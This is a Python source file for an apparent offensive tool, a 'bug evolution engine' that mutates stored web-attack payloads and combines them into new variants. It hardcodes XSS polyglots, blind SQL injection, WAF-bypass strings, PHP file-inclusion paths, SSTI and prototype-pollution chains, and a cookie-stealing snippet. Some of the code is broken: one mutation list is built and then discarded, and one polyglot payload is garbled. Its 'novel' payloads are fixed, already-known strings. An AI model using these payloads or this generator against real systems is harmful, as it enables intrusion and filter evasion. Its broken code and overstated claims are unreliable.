import re
import time
import json
import os
import random
import hashlib
from typing import Dict, List, Any, Tuple
from urllib.parse import urlparse, urljoin
from collections import defaultdict


class BugEvolution:
    """Bug Evolution Engine — creates NEW bugs from existing ones.
    
    How it works:
    1. COLLECT: Gather all known bugs (from datasets, scans, CVEs)
    2. ANALYZE: Understand WHY each bug works (root cause)
    3. MUTATE: Change the bug slightly to create new variants
    4. COMBINE: Merge multiple bugs to create novel chains
    5. EVOLVE: Use feedback to improve mutations
    6. VALIDATE: Test if new bugs actually work
    """

    def __init__(self, data_dir="datasets"):
        self.data_dir = data_dir
        self.known_bugs = []
        self.evolved_bugs = []
        self.mutation_history = []
        self._load_knowledge()

    def _load_knowledge(self):
        """Load all known bugs from datasets."""
        for fname in os.listdir(self.data_dir):
            if not fname.endswith('.json') or fname == 'seed_patterns.json':
                continue
            try:
                path = os.path.join(self.data_dir, fname)
                with open(path, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                if isinstance(data, list):
                    for r in data:
                        if r.get('payload') or r.get('description'):
                            self.known_bugs.append(r)
            except:
                pass
        
        print(f"  Loaded {len(self.known_bugs)} known bugs")

    def evolve(self, target_context: Dict = None) -> List[Dict]:
        """Main evolution loop — create new bugs from existing ones."""
        print(f"\n  [BUG EVOLUTION] Starting evolution...")
        print(f"  Known bugs: {len(self.known_bugs)}")
        
        new_bugs = []
        
        # Step 1: Mutate existing bugs
        print(f"\n  [1] MUTATING existing bugs...")
        mutated = self._mutate_bugs()
        new_bugs.extend(mutated)
        print(f"    Created: {len(mutated)} mutations")
        
        # Step 2: Combine bugs into new forms
        print(f"\n  [2] COMBINING bugs...")
        combined = self._combine_bugs()
        new_bugs.extend(combined)
        print(f"    Created: {len(combined)} combinations")
        
        # Step 3: Context-aware evolution
        if target_context:
            print(f"\n  [3] EVOLVING for target context...")
            evolved = self._context_evolve(target_context)
            new_bugs.extend(evolved)
            print(f"    Created: {len(evolved)} context-evolved bugs")
        
        # Step 4: Novel generation
        print(f"\n  [4] GENERATING novel bugs...")
        novel = self._generate_novel()
        new_bugs.extend(novel)
        print(f"    Created: {len(novel)} novel bugs")
        
        # Step 5: Deduplicate and rank
        unique = self._deduplicate(new_bugs)
        ranked = self._rank_by_novelty(unique)
        
        self.evolved_bugs.extend(ranked)
        
        print(f"\n  EVOLUTION COMPLETE")
        print(f"    New bugs: {len(ranked)}")
        print(f"    Total evolved: {len(self.evolved_bugs)}")
        
        return ranked

    def _mutate_bugs(self) -> List[Dict]:
        """Mutate existing bugs to create new variants."""
        mutations = []
        
        for bug in self.known_bugs[:500]:
            payload = str(bug.get('payload', ''))
            vuln_type = str(bug.get('vulnerability', bug.get('type', '')))
            
            if not payload or len(payload) < 3:
                continue
            
            # Mutation 1: Encoding mutations
            mutations.extend(self._encoding_mutate(payload, vuln_type))
            
            # Mutation 2: Context mutations
            mutations.extend(self._context_mutate(payload, vuln_type))
            
            # Mutation 3: Payload splitting
            mutations.extend(self._split_mutate(payload, vuln_type))
            
            # Mutation 4: Case manipulation
            mutations.extend(self._case_mutate(payload, vuln_type))
            
            # Mutation 5: Character substitution
            mutations.extend(self._char_substitute(payload, vuln_type))
        
        return mutations

    def _encoding_mutate(self, payload: str, vuln_type: str) -> List[Dict]:
        """Create encoding-based mutations."""
        mutations = []
        
        # URL encoding
        url_encoded = ''.join(f'%{ord(c):02x}' for c in payload if ord(c) < 128)
        if url_encoded != payload:
            mutations.append({
                'payload': url_encoded,
                'vulnerability': vuln_type,
                'mutation': 'url_encoding',
                'description': f'URL-encoded variant of {vuln_type}',
                'source': 'mutation',
            })
        
        # Double URL encoding
        double_encoded = ''.join(f'%25{ord(c):02x}' for c in payload if ord(c) < 128)
        mutations.append({
            'payload': double_encoded,
            'vulnerability': vuln_type,
            'mutation': 'double_url_encoding',
            'description': f'Double URL-encoded {vuln_type}',
            'source': 'mutation',
        })
        
        # HTML entity encoding
        html_encoded = payload.replace('<', '&lt;').replace('>', '&gt;').replace('"', '&quot;')
        if html_encoded != payload:
            mutations.append({
                'payload': html_encoded,
                'vulnerability': vuln_type,
                'mutation': 'html_entity',
                'description': f'HTML entity encoded {vuln_type}',
                'source': 'mutation',
            })
        
        # Unicode encoding
        unicode_payload = ''.join(f'\\u{ord(c):04x}' for c in payload[:50] if ord(c) < 128)
        mutations.append({
            'payload': unicode_payload,
            'vulnerability': vuln_type,
            'mutation': 'unicode',
            'description': f'Unicode encoded {vuln_type}',
            'source': 'mutation',
        })
        
        return mutations

    def _context_mutate(self, payload: str, vuln_type: str) -> List[Dict]:
        """Create context-based mutations."""
        mutations = []
        
        # HTML context
        mutations.append({
            'payload': f'">{payload}',
            'vulnerability': vuln_type,
            'mutation': 'html_attribute_break',
            'description': f'{vuln_type} in HTML attribute context',
            'source': 'mutation',
        })
        
        # JavaScript context
        mutations.append(f"');{payload}//")
        mutations_list = [{
            'payload': f"');{payload}//",
            'vulnerability': vuln_type,
            'mutation': 'js_context',
            'description': f'{vuln_type} in JavaScript string context',
            'source': 'mutation',
        }]
        
        # URL context
        mutations_list.append({
            'payload': f'javascript:{payload}',
            'vulnerability': vuln_type,
            'mutation': 'url_context',
            'description': f'{vuln_type} in URL context',
            'source': 'mutation',
        })
        
        return mutations_list

    def _split_mutate(self, payload: str, vuln_type: str) -> List[Dict]:
        """Split payload across multiple parameters."""
        mutations = []
        
        if len(payload) > 10:
            mid = len(payload) // 2
            mutations.append({
                'payload': f'part1={payload[:mid]}&part2={payload[mid:]}',
                'vulnerability': vuln_type,
                'mutation': 'parameter_split',
                'description': f'{vuln_type} split across parameters',
                'source': 'mutation',
            })
        
        return mutations

    def _case_mutate(self, payload: str, vuln_type: str) -> List[Dict]:
        """Create case-based mutations."""
        mutations = []
        
        # Mixed case
        mixed = ''.join(c.upper() if i % 2 else c.lower() for i, c in enumerate(payload))
        mutations.append({
            'payload': mixed,
            'vulnerability': vuln_type,
            'mutation': 'mixed_case',
            'description': f'Mixed case {vuln_type}',
            'source': 'mutation',
        })
        
        return mutations

    def _char_substitute(self, payload: str, vuln_type: str) -> List[Dict]:
        """Character substitution mutations."""
        mutations = []
        
        # Space to tab/newline
        tab_payload = payload.replace(' ', '\t')
        mutations.append({
            'payload': tab_payload,
            'vulnerability': vuln_type,
            'mutation': 'space_to_tab',
            'description': f'Space→tab {vuln_type}',
            'source': 'mutation',
        })
        
        # Single to double quotes
        if "'" in payload:
            double_quote = payload.replace("'", '"')
            mutations.append({
                'payload': double_quote,
                'vulnerability': vuln_type,
                'mutation': 'quote_swap',
                'description': f'Single→double quote {vuln_type}',
                'source': 'mutation',
            })
        
        return mutations

    def _combine_bugs(self) -> List[Dict]:
        """Combine multiple bugs into new forms."""
        combinations = []
        
        # Group by type
        by_type = defaultdict(list)
        for bug in self.known_bugs:
            vuln = str(bug.get('vulnerability', bug.get('type', 'unknown')))
            by_type[vuln].append(bug)
        
        # Combine XSS + SSTI
        xss_payloads = [b['payload'] for b in by_type.get('xss', [])[:5] if b.get('payload')]
        ssti_payloads = [b['payload'] for b in by_type.get('ssti', [])[:5] if b.get('payload')]
        
        for xss in xss_payloads:
            for ssti in ssti_payloads:
                combinations.append({
                    'payload': f'{ssti}{xss}',
                    'vulnerability': 'xss_ssti_combo',
                    'mutation': 'combination',
                    'description': 'SSTI + XSS combined payload',
                    'source': 'combination',
                })
        
        # Combine SQLi + XSS
        sqli_payloads = [b['payload'] for b in by_type.get('sqli', [])[:5] if b.get('payload')]
        for sqli in sqli_payloads:
            for xss in xss_payloads:
                combinations.append({
                    'payload': f'{sqli}{xss}',
                    'vulnerability': 'sqli_xss_combo',
                    'mutation': 'combination',
                    'description': 'SQLi + XSS combined payload',
                    'source': 'combination',
                })
        
        # Combine SSRF + SSTI
        ssrf_payloads = [b['payload'] for b in by_type.get('ssrf', [])[:3] if b.get('payload')]
        for ssrf in ssrf_payloads:
            for ssti in ssti_payloads:
                combinations.append({
                    'payload': f'{ssti}{ssrf}',
                    'vulnerability': 'ssti_ssrf_combo',
                    'mutation': 'combination',
                    'description': 'SSTI + SSRF combined payload',
                    'source': 'combination',
                })
        
        return combinations

    def _context_evolve(self, context: Dict) -> List[Dict]:
        """Evolve bugs based on target context."""
        evolved = []
        
        tech = context.get('tech', {})
        body = context.get('body', '')
        
        # If React detected, evolve DOM XSS payloads
        if 'react' in str(tech).lower() or 'react' in body.lower():
            evolved.extend([
                {'payload': '{"__proto__":{"dangerouslySetInnerHTML":{"__html":"<img src=x onerror=alert(1)>"}}}', 'vulnerability': 'prototype_pollution_xss', 'source': 'context_evolution'},
                {'payload': 'javascript:void(document.querySelector("[dangerouslySetInnerHTML]").dangerouslySetInnerHTML={__html:"<img src=x onerror=alert(1)>"})', 'vulnerability': 'react_dom_xss', 'source': 'context_evolution'},
            ])
        
        # If PHP detected, evolve PHP-specific payloads
        if 'php' in str(tech).lower() or '.php' in body.lower():
            evolved.extend([
                {'payload': "O:8:\"stdClass\":0:{}", 'vulnerability': 'php_deserialization', 'source': 'context_evolution'},
                {'payload': "php://filter/convert.base64-encode/resource=index.php", 'vulnerability': 'php_lfi', 'source': 'context_evolution'},
            ])
        
        # If API detected, evolve API-specific payloads
        if '/api/' in body or 'graphql' in body.lower():
            evolved.extend([
                {'payload': '{"query":"{__schema{types{name fields{name}}}}"}', 'vulnerability': 'graphql_introspection', 'source': 'context_evolution'},
                {'payload': '[{"query":"{user(id:1){email}}"},{"query":"{user(id:2){email}}"}]', 'vulnerability': 'graphql_batching', 'source': 'context_evolution'},
            ])
        
        return evolved

    def _generate_novel(self) -> List[Dict]:
        """Generate completely novel bug patterns."""
        novel = []
        
        # Novel: Polyglot payloads (work across multiple contexts)
        novel.extend([
            {'payload': 'jaVasCript:/*-/*`/*\\`/*\'/*"/**/(/* */oNcliCk=alert() )//%%0telerik0telerik//>\\u003csvg/onload=alert()//>', 
             'vulnerability': 'polyglot_xss', 'source': 'novel_generation'},
            {'payload': '"><img src=x onerror=alert(1)>\'-alert(1)-\'',
             'vulnerability': 'polyglot_xss', 'source': 'novel_generation'},
        ])
        
        # Novel: Time-based blind attacks
        novel.extend([
            {'payload': "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--", 'vulnerability': 'blind_sqli_time', 'source': 'novel_generation'},
            {'payload': "'; WAITFOR DELAY '0:0:5'--", 'vulnerability': 'blind_sqli_mssql', 'source': 'novel_generation'},
            {'payload': "' AND 1=(SELECT COUNT(*) FROM INFORMATION_SCHEMA.TABLES A, INFORMATION_SCHEMA.TABLES B, INFORMATION_SCHEMA.TABLES C)--", 'vulnerability': 'blind_sqli_heavy', 'source': 'novel_generation'},
        ])
        
        # Novel: WAF bypass techniques
        novel.extend([
            {'payload': "<img/src=x/oNerror=alert(1)>", 'vulnerability': 'xss_waf_bypass', 'source': 'novel_generation'},
            {'payload': "<svg/onload=alert(1)//", 'vulnerability': 'xss_waf_bypass', 'source': 'novel_generation'},
            {'payload': "' /*!50000UNION*/ /*!50000SELECT*/ 1,2,3--", 'vulnerability': 'sqli_waf_bypass', 'source': 'novel_generation'},
        ])
        
        # Novel: Chain exploits
        novel.extend([
            {'payload': 'Cookie: role=admin; document.cookie="steal="+document.cookie', 
             'vulnerability': 'cookie_chain_exploit', 'source': 'novel_generation'},
            {'payload': '{"__proto__":{"role":"admin"},"query":"{{config.items()}}"}',
             'vulnerability': 'proto_ssti_chain', 'source': 'novel_generation'},
        ])
        
        return novel

    def _deduplicate(self, bugs: List[Dict]) -> List[Dict]:
        """Remove duplicate bugs."""
        seen = set()
        unique = []
        for bug in bugs:
            key = f"{bug.get('vulnerability', '')}:{str(bug.get('payload', ''))[:50]}"
            if key not in seen:
                seen.add(key)
                unique.append(bug)
        return unique

    def _rank_by_novelty(self, bugs: List[Dict]) -> List[Dict]:
        """Rank bugs by how novel/unique they are."""
        for bug in bugs:
            # Novel bugs from 'novel_generation' source get highest score
            if bug.get('source') == 'novel_generation':
                bug['novelty_score'] = 1.0
            elif bug.get('source') == 'context_evolution':
                bug['novelty_score'] = 0.8
            elif bug.get('source') == 'combination':
                bug['novelty_score'] = 0.6
            elif bug.get('source') == 'mutation':
                bug['novelty_score'] = 0.4
            else:
                bug['novelty_score'] = 0.2
        
        bugs.sort(key=lambda x: -x.get('novelty_score', 0))
        return bugs

    def save_evolved(self, path: str = None):
        """Save evolved bugs to file."""
        if not path:
            path = os.path.join(self.data_dir, 'evolved_bugs.json')
        
        with open(path, 'w', encoding='utf-8') as f:
            json.dump(self.evolved_bugs, f, indent=2, ensure_ascii=False)
        
        print(f"  Saved {len(self.evolved_bugs)} evolved bugs to {path}")

    def get_stats(self) -> Dict:
        return {
            'known_bugs': len(self.known_bugs),
            'evolved_bugs': len(self.evolved_bugs),
            'mutation_history': len(self.mutation_history),
        }
